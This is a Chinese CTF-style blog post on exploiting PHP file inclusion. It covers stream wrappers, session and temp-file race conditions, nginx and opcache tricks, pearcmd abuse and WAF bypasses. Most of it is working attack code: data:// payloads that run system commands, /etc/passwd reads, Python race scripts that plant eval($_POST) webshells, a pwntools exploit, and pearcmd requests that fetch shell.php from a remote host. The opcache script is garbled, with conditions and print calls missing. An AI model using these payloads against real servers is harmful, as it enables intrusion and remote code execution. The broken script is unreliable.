---
title: 文件包含漏洞
published: 2026-12-18
description: '21学的CTF，朝花夕拾。来看看古人是怎么打CTF的'
image: ''
tags: [Web安全, CTF, PHP]
category: 'Web安全'
draft: false 
lang: ''
---

# 文件包含漏洞

> 本文基于PHP
>

```PHP
include: 找不到被包含的文件时只会产生警告，脚本将继续执行。
include_once: 和include()语句类似，唯一区别是如果该文件中的代码已经被包含，则不会再次包含。
require: 找不到被包含的文件时会产生致命错误，并停止脚本。
require_once: 和require()语句类似，唯一区别是如果该文件中的代码已经被包含，则不会再次包含。
```

远程文件包含（Remote File Inclusion， RFI）是指包含远程服务器上的文件，需要在`php.ini`中设置`allow_url_include=On`

## 伪协议

**伪协议**（在 PHP 中常叫流封装器 / Stream Wrappers，在浏览器中常见 URI Scheme）是一类长得像网络协议、但并不走传统网络传输的特殊访问机制

```
file:// — 访问本地文件系统
http:// — 访问 HTTP(s) 网址
ftp:// — 访问 FTP(s) URLs
php:// — 访问各个输入/输出流（I/O streams）
zlib:// — 压缩流
data:// — 数据（RFC 2397）
glob:// — 查找匹配的文件路径模式
phar:// — PHP 归档
ssh2:// — 安全外壳协议 2
rar:// — RAR
ogg:// — 音频流
expect:// — 处理交互式的流
```

### 支持伪协议的函数

```php
fopen()
file_get_contents()
copy()
parse_ini_file()
readfile()
file_put_contents()
mkdir()
tempnam()
touch()
move_uploaded_file()
rename()
unlink()
rmdir()
require()
include()
require_once()
include_once()
ZipArchive::open()
```

### file://

`file://`用于访问本地文件系统

使用条件：`allow_url_fopen=On/Off、allow_url_include=On/Off`

```
file:///etc/hosts
```

### php://

#### php://filter

使用条件：`allow_url_fopen=On/Off、allow_url_include=On/Off`

| 名称                        | 描述                                                         |
| --------------------------- | ------------------------------------------------------------ |
| `resource=<要过滤的数据流>` | 这个参数是必须的。它指定了你要筛选过滤的数据流。             |
| `read=<读链的筛选列表>`     | 该参数可选。可以设定一个或多个过滤器名称，以管道符（`|`）分隔。 |
| `write=<写链的筛选列表>`    | 该参数可选。可以设定一个或多个过滤器名称，以管道符（`|`）分隔。 |
| `<两个链的筛选列表>`        | 任何没有以 `read=` 或 `write=` 作前缀 的筛选器列表会视情况应用于读或写链。 |

字符串过滤器：

```php
string.rot13
string.toupper
string.tolower
string.strip_tags // < 7.3.0
```

转换过滤器：

```php
convert.base64-encode
convert.base64-decode //自动忽略非正常编码的字符
convert.quoted-printable-encode
convert.quoted-printable-decode
convert.iconv.*
```

压缩过滤器：

```php
zlib.deflate
zlib.inflate
bzip2.compress
bzip2.decompress
php://filter/convert.base64-encode/resource=
php://filter/convert.iconv.ASCII.UCS-2BE/resource=index.php php://filter/convert.iconv.utf-8.utf-7/resource=index.php
```

还可以利用`include`自动urlencode的特性编码绕过
解码可以绕过**包含die()**

#### php://input

使用条件：`allow_url_fopen=On/Off、allow_url_include=On`

`enctype="multipart/form-data"`文件上传时`php://input`无效

### data://

使用条件：`allow_url_include=On、allow_url_fopen=On`

`data://`协议构造出一段字符串

```PHP
data:[<mediatype>][;base64],<data>
```

用法：`data://text/plain;base64,`

```PYTHON
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg
data:text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg
```

- `?c=data:text/plain,<?php system('ls')?>`  `?c=data:text/plain;base64,PD9waHAgcGhwaW5mbygpPz4`  `?c=data:,<?php system('ls')?>`
- file协议包含  `file:///etc/passwd`  `file://localhost/etc/passwd`

### zip://

zip 协议：php5.2.x 需要绝对路径

### phar://

[Phar反序列化](../phpus)
 使用条件：`allow_url_include=On、allow_url_fopen=On`
 PHP>5.3

## 包含次数限制绕过

include_once()通过php_sys_lstat()获取文件路径，即lstat()，最多解析40层符号链接（由**SYMLOOP_MAX**决定），于是使用41个指向自己的符号链接绕过

```
/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root
```

## session包含

[Session反序列化](../phpus)
 会话机制(session)在PHP中用于保持用户连续访问Web应用时的相关数据。

```
PHP`将`session`以文件的形式存储在服务器某个文件中，可以在`php.ini`里面设置`session`的存储位置`session.save_path
```

默认路径

```c
/var/lib/php/sess_PHPSESSID
/var/lib/php/sessions/sess_PHPSESSID
/tmp/sess_PHPSESSID
/tmp/sessions/sess_PHPSESSID
```

`php.ini`中关于`session`和`upload_progress`的几个默认配置

```c
session.upload_progress.enabled = on
session.upload_progress.cleanup = on
session.upload_progress.prefix = "upload_progress_"
session.upload_progress.name = "PHP_SESSION_UPLOAD_PROGRESS"
session.upload_progress.freq = "1%"
session.upload_progress.min_freq = "1"
session.use_strict_mode = "0" //可以自定义session_id
```

`PHPSESSID=aaa`，`PHP`将会在服务器上创建一个文件：`/tmp/sess_aaa`
 由于会立即清除，需要条件竞争

```python
import io
import sys
import requests
import threading

host = 'http://003ae9af-2700-4283-99e8-da47b33de836.node4.buuoj.cn:81/flflflflag.php'
sessid = 'xxx'

def POST(session):
    while True:
        f = io.BytesIO(b'a' * 1024 * 50)
        session.post(
            host,
            data={"PHP_SESSION_UPLOAD_PROGRESS":"<?php phpinfo();fputs(fopen('shell.php','w'),'<?php @eval($_POST[cmd])?>');?>"},
            files={"file":('a.txt', f)},
            cookies={'PHPSESSID':sessid}
        )

def READ(session):
    while True:
        response = session.get(f'{host}?file=/tmp/sess_{sessid}')
        if 'flag{' not in response.text:
            print('[+++]retry')
        else:
            print(response.text)
            sys.exit(0)

with requests.session() as session:
    t1 = threading.Thread(target=POST, args=(session, ))
    t1.daemon = True
    t1.start()
    READ(session)
```

然后在`PHP_SESSION_UPLOAD_PROGRESS`下添加一句话木马，上传multipart，这样就会往指定的`session`文件中写入我们想要的内容

```html
<!doctype html>
<html>
<body>
<form action="http://192.168.43.82/index.php" method="POST" enctype="multipart/form-data">
    <input type="hidden" name="PHP_SESSION_UPLOAD_PROGRESS" value="<?php phpinfo();?>" />
    <input type="file" name="file" />
    <input type="submit" />
</form>
</body>
</html>
```

## php临时文件包含

### 条件竞争

当通过POST/PUT上传文件时，`PHP`会将这个文件保存成一个临时文件（通常是`/tmp/php[6个随机字符]`），文件名可以在`$_FILES`变量中找到。这个临时文件，在请求结束后就会被删除。

可以利用`phpinfo`打印出所有的变量，获取临时文件路径，从而包含
 如果目标环境开启了`output_buffering`，可以利用`php`默认的输出缓冲区大小为`4096`，上传大型文件后条件竞争

### 线程崩溃

7.0<=php<=7.1.19

```r
php://filter/string.strip_tags/resource=/etc/passwd
<?php file(urldecode('php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAAAAAAFAAAAAAAAAAAAAA%ff%ff%ff%ff%ff%ff%ff%ffAAAAAAAAAAAAAAAAAAAAAAAA'));
```

`strip_tags` , 可以让 php 执行的时候直接出现 Segment Fault , 这样 php 的垃圾回收机制就不会在继续执行 , 导致 POST 的文件会保存在系统的缓存目录下

```python
import requests
url = "https://eae07757-1a87-40c5-955d-58ec51004989.challenge.ctf.show/?file=php://filter/string.strip_tags/resource=/etc/passwd"
data = [
	('file', ('a.php', "@<?php\r\neval(\x24_POST['a']);\r\necho 123;\r\n?>", 'application/octet-stream'))
]
requests.post(url, files=data)
import requests
from io import BytesIO
url="http://f0af8aa4-9e9c-40a8-9003-175dbc6f69f8.node3.buuoj.cn/flflflflag.php?file=php://filter/string.strip_tags/resource=/etc/passwd"
payload="<?php phpinfo();?>"
files={
    "file":BytesIO(payload.encode())
}
r=requests.post(url=url,files=files,allow_redirects=False)

print(r.text)
```

## compress.zlib临时文件包含

使用`compress.zlib://`来生成临时文件，需要自己开一个http server返回大文件
 利用 `compress.zlib://http://` `compress.zlib://ftp://` 来上传任意文件，并保持 HTTP 长链接竞争保存我们的临时文件

```python
from pwn import *
import requests
import re
import threading
import time


for gg in range(100):

    r = remote("192.168.34.1", 8004)
    l = listen(8080)
    
    data = '''name={}&file=compress.zlib://http://192.168.151.132:8080'''.format("a"*8050)

    payload = '''POST / HTTP/1.1
Host: 192.168.34.1:8004
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:56.0) Gecko/20100101 Firefox/56.0
Content-Length: {}
Content-Type: application/x-www-form-urlencoded
Connection: close
Cookie: PHPSESSID=asdasdasd
Upgrade-Insecure-Requests: 1
{}'''.format(len(data), data).replace("\n","\r\n")


    r.send(payload)
    try:
        r.recvuntil('your sandbox: ')
    except EOFError:
        print("[ERROR]: EOFERROR")
        # l.close()
        r.close()
        continue
    # dirname = r.recv(70)
    dirname = r.recvuntil('\n', drop=True) + '/'

    print("[DEBUG]:" + dirname)

    # send trash
    c = l.wait_for_connection()
    resp = '''HTTP/1.1 200 OK
Date: Sun, 29 Dec 2019 05:22:47 GMT
Server: Apache/2.4.18 (Ubuntu)
Vary: Accept-Encoding
Content-Length: 534
Content-Type: text/html; charset=UTF-8
{}'''.format('A'* 5000000).replace("\n","\r\n")
    c.send(resp)


    # get filename
    r2 = requests.get("http://192.168.34.1:8004/.well-known../"+ dirname + "/")
    try:
        tmpname = "php" + re.findall(">php(.*)<\/a",r2.text)[0]
        print("[DEBUG]:" + tmpname)
    except IndexError:
        l.close()
        r.close()
        print("[ERROR]: IndexErorr")
        continue
    def job():
        time.sleep(0.01)
        phpcode = 'wtf<?php system("/readflag");?>';
        c.send(phpcode)

    t = threading.Thread(target = job)
    t.start()

    # file_get_contents and include tmp file
    exp_file = dirname + "/" + tmpname
    print("[DEBUG]:"+exp_file)
    r3 = requests.post("http://192.168.34.1:8004/", data={'file':exp_file})
    print(r3.status_code,r3.text)
    if "wtf" in r3.text:
        break

    t.join()
    r.close()
    l.close()
    #r.interactive()
```

## nginx包含

### 日志文件

```
/var/log/nginx/access.log
/var/log/nginx/error_log
```

修改UA后进行访问

### fastcgi临时文件

1. 当nginx接收fastcgi响应过大（>32KB）则会将一部分内容以临时文件的形式存在硬盘上
2. 临时文件会被很快清除，但是`/proc/pid/fd/x`依然可以取到这个临时文件的内容，pid和fd需要遍历

通过/proc/cmdline判断是否为worker进程，/proc/cpuinfo得到核心数，worker数量不超过核心数量

### body临时文件

产生的临时文件在/var/lib/nginx/body会立即清除，方法同fastcgi

## FilterChain

使用filter转换编码生成字符，然后构造出webshell
 https://github.com/synacktiv/php_filter_chain_generator

## opcache

OPcache通过将PHP脚本预编译的字节码存储到共享内存中来提升PHP的性能， 存储预编译字节码的好处就是省去了每次加载和解析PHP脚本的开销

opcache.file_cache说明在/var/www/cache/下存在着 PHP 的缓存文件

```c
/var/www/cache/[md5]/var/www/html/flag.php.bin
```

这个md5被称为 system id,它的计算算法是固定的，由php版本号、zend extension id、Zend Bin ID，这三样拼接起来md5即可，而这3种东西正好全都在phpinfo里可以拿到

计算

```python
import sys
import re
import requests
import md5
# python2 -m pip install -I packaging==17.0


url = 'http://y1ng.vip:4332/'
phpinfo_url = url + '/?phpinfo'

text = requests.get(phpinfo_url).text
php_version = re.search('<tr><td class="e">PHP Version </td><td class="v">(.*) </td></tr>', text)
None:
    php_version = re.search('<h1 class="p">PHP Version (.*)', text)
None:
    "No PHP version found, is this a phpinfo file?"
    exit(0)
php_version = php_version.group(1)
php_greater_74 = (version.parse(0]))
zend_extension_id = re.search('<tr><td class="e">Zend Extension Build </td><td class="v">(.*) </td></tr>', text)
None:
    "No Zend Extension Build found."
    exit(0)
zend_extension_id = zend_extension_id.group(1)
architecture = re.search('<tr><td class="e">System </td><td class="v">(.*) </td></tr>', text)
None:
    "No System info found."
    exit(0)
architecture = architecture.group(1]
"x86_64":
    bin_id_suffix = "48888"
else:
    bin_id_suffix = "44444"
if php_greater_74:
    zend_bin_id = "BIN_" + bin_id_suffix
else:
    zend_bin_id = "BIN_SIZEOF_CHAR" + bin_id_suffix
not php_greater_74:
    "x86_64":
        alt_bin_id_suffix = "148888"
    else:
        alt_bin_id_suffix = "144444"

    alt_zend_bin_id = "BIN_" + alt_bin_id_suffix
"PHP version : " + php_version
"Zend Extension ID : " + zend_extension_id
"Zend Bin ID : " + zend_bin_id
" architecture"
digest = md5(php_version + zend_extension_id + zend_bin_id).hexdigest()
"------------"
"System ID : " + digest
not php_greater_74:
    alt_digest = md5(php_version + zend_extension_id + alt_zend_bin_id).hexdigest()
    "PHP lower than 7.4 detected, an alternate Bin ID is possible:"
    "Alternate Zend Bin ID : " + alt_zend_bin_id
    "Alternate System ID : " + alt_digest
"------------"
```

## pearcmd

PEAR是为PHP扩展与应用库(PHP Extension and Application Repository)，它是一个PHP扩展及应用的一个代码仓库
 类似于composer，用于代码的下载与管理。

pearcmd.php的位置为`/usr/share/php/pearcmd.php`

在phpinfo中如果看到`register_argc_argv`为On，可以获取外部的参数，以`+`作为分隔符

### download

下载到当前目录（可能没权限）

### install

默认下载到/tmp目录或/tmp/pear/download/目录

```bash
pear install -R /tmp http://vps/shell.php
pear install http://vps/shell.php
GET /?include=/usr/local/lib/php/pearcmd.php&+install+http://1.13.160.144:8000/shell.php HTTP/1.1
GET /?include=/usr/local/lib/php/pearcmd.php&+config-create+/<?=eval($_POST[hack])?>+/tmp/hack.php HTTP/1.1
```

可能写入序列化的配置不生效

```http
GET /?+config-create+/&file=/usr/local/lib/php/pearcmd&/<?=@eval($_POST['cmd']);?>+/tmp/shell.php HTTP/1.1
```

## 远程文件包含

### RCE

http包含远程服务器的webshell
 使用条件：`allow_url_fopen=On、allow_url_include=On`

php://input POST传webshell
 使用条件：`allow_url_include=On`

## WAF绕过

### 关键词匹配

```
php://filter/xxxxx/convert.base64-encode
php://filter/xxxxx/convert.base64-encode/resource=1.php/.
```

### 截断

```php
include $a.".php";
```

`%00`截断
 `?`截断
 `./`过长截断，windows>256字符，Linux>4096字符
